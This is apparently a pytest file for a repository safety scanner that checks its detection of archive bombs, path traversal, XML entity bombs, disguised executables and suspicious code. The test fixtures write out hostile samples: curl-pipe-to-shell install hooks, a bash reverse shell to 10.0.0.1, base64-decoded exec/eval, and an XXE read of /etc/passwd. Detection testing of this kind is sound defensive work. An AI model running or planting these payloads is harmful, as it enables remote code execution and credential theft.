import io
import json
import os
import tarfile
import time
import zipfile

import pytest
from helpers import rules

from repodoctor_core import child, config, proc, safety


def look(tmp_path, name: str, data: bytes) -> dict:
    at = tmp_path / "copy"
    at.write_bytes(data)
    return safety.inspect({"files": [{"path": name, "size": len(data), "mode": "100644", "at": str(at)}]})


def found(seen: dict) -> list[tuple[str, str]]:
    return [(h["rule"], h["kind"]) for h in seen["hits"]]


def zipped(files: dict[str, bytes]) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in files.items():
            z.writestr(name, data)
    return out.getvalue()


def tarred(files: dict[str, bytes], mode="w:gz") -> bytes:
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode=mode) as t:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return out.getvalue()


@pytest.mark.parametrize("mode", ["w", "w:gz", "w:bz2", "w:xz"])
def test_ordinary_archives(tmp_path, mode):
    seen = look(tmp_path, "a.tar", tarred({"a/b.txt": b"hello" * 100}, mode))
    assert not seen["hits"] and not seen["gaps"] and seen["checked"]["archives"] == 1
    assert not look(tmp_path, "a.zip", zipped({"a.txt": b"x", "dir/": b""}))["hits"]


@pytest.mark.parametrize("make", [zipped, tarred])
def test_bomb(tmp_path, monkeypatch, make):
    monkeypatch.setattr(config, "MAX_UNPACKED", 5 * config.MB)
    assert found(look(tmp_path, "a.bin", make({"zeros": bytes(8 * config.MB)}))) == [("archive-bomb", "threat")]
    # Inside another archive, it is reported once and for the outer one
    assert found(look(tmp_path, "a.bin", zipped({"in.zip": make({"zeros": bytes(8 * config.MB)})}))) == [("archive-bomb", "threat")]


def test_large_but_honest(tmp_path, monkeypatch):
    monkeypatch.setattr(config, "MAX_UNPACKED", config.MB)
    assert found(look(tmp_path, "a.zip", zipped({"noise": os.urandom(2 * config.MB)}))) == [("archive-size", "limit")]


def test_nested_paths_and_damage(tmp_path):
    data = b"x"
    for _ in range(6):
        data = zipped({"in.zip": data})
    assert found(look(tmp_path, "a.zip", data)) == [("archive-depth", "limit")]
    assert found(look(tmp_path, "a.zip", zipped({"../../evil.txt": b"x"}))) == [("archive-path", "suspicious")]
    assert found(look(tmp_path, "a.tar", tarred({"/etc/x": b"x"}))) == [("archive-path", "suspicious")]
    whole = tarred({"a": os.urandom(5000)})
    assert "archives" in look(tmp_path, "a.tgz", whole[:len(whole) // 2])["gaps"]
    assert "7z" in look(tmp_path, "a.7z", b"7z\xbc\xaf\x27\x1c" + bytes(50))["gaps"]["archives"]


def test_xml(tmp_path):
    levels = "".join(f'<!ENTITY a{i} "{f"&a{i - 1};" * 10}">' for i in range(1, 10))
    bomb = f'<!DOCTYPE x [<!ENTITY a0 "lol">{levels}]><x>&a9;</x>'.encode()
    assert found(look(tmp_path, "a.xml", bomb)) == [("xml-bomb", "threat")]
    assert found(look(tmp_path, "a.xml", b'<!DOCTYPE x [<!ENTITY a "&b;"><!ENTITY b "&a;">]><x>&a;</x>')) == [("xml-circle", "threat")]
    assert found(look(tmp_path, "a.xml", b'<!DOCTYPE x [<!ENTITY a SYSTEM "file:///etc/passwd">]><x>&a;</x>')) == [("xml-outside", "suspicious")]
    assert found(look(tmp_path, "a.svg", b'<!DOCTYPE x [<!ENTITY ns "http://example.com/">]><x a="&ns;"/>')) == []


def test_programs(tmp_path):
    elf = b"\x7fELF" + bytes(100)
    assert found(look(tmp_path, "tool", elf)) == [("compiled-program", "suspicious")]
    seen = look(tmp_path, "docs/cat.png", elf)
    assert found(seen) == [("disguised-program", "suspicious")] and seen["hits"][0]["strong"]
    assert found(look(tmp_path, "a.zip", zipped({"cat.jpg": elf}))) == [("disguised-program", "suspicious")]
    assert found(look(tmp_path, "gpj.\u202eexe", b"x")) == [("hidden-name", "suspicious")]
    assert found(look(tmp_path, "A.class", b"\xca\xfe\xba\xbe\0\0\0\x41" + bytes(50))) == []


@pytest.mark.parametrize(("name", "text", "rule"), [
    ("package.json", json.dumps({"scripts": {"postinstall": "curl http://x.example/a | sh"}}), "install-script"),
    ("setup.py", "import os\nos.system('curl http://x.example/a | bash')\n", "install-script"),
    ("a.sh", "bash -i >& /dev/" + "tcp/10.0.0.1/99 0>&1", "reverse-shell"),
    ("a.py", "ex" + "ec(base64.b64decode('eA=='))", "hidden-code"),
    ("a.js", "ev" + "al(atob('eA=='))", "hidden-code"),
])
def test_code(tmp_path, name, text, rule):
    assert found(look(tmp_path, name, text.encode())) == [(rule, "suspicious")]


@pytest.mark.parametrize(("name", "text"), [
    ("package.json", json.dumps({"scripts": {"postinstall": "node build.js", "test": "curl x | sh"}})),
    ("README.md", "curl https://x.example | sh"), ("a.py", "eval('1')\nbase64.b64decode(x)\n"), ("package.json", "[]"),
])
def test_innocent_code(tmp_path, name, text):
    assert found(look(tmp_path, name, text.encode())) == []


def test_a_threat_stops_the_scan(scan):
    report = scan({"a.xml": '<!DOCTYPE x [<!ENTITY a "&a;">]><x>&a;</x>', "bad.py": "import os\n"})
    assert rules(report) == ["safety:xml-circle"] and report["score"]["total"] is None
    assert {c["status"] for c in report["checks"]} == {"unavailable"}
    assert not list((report["folder"] / "src").iterdir())


def test_the_child_can_be_stopped(tmp_path):
    with pytest.raises(proc.Stopped) as stop:
        child.call("safety", {"files": []}, tmp_path / "a", proc.Cancel(time.monotonic() - 1))
    assert stop.value.why == "timed_out"
    with pytest.raises(proc.Stopped) as stop:
        child.call("safety", {}, tmp_path / "b", proc.Cancel())
    assert stop.value.why == "crashed"


def test_a_safety_check_that_dies_is_a_gap(scan, monkeypatch):
    def dies(task, *args):
        raise proc.Stopped("memory") if task == "safety" else proc.Stopped("crashed")

    monkeypatch.setattr(child, "call", dies)
    report = scan({"a.py": "x = 1\n"})
    assert report["safety"]["status"] == "not_checked" and report["score"]["total"] <= 89
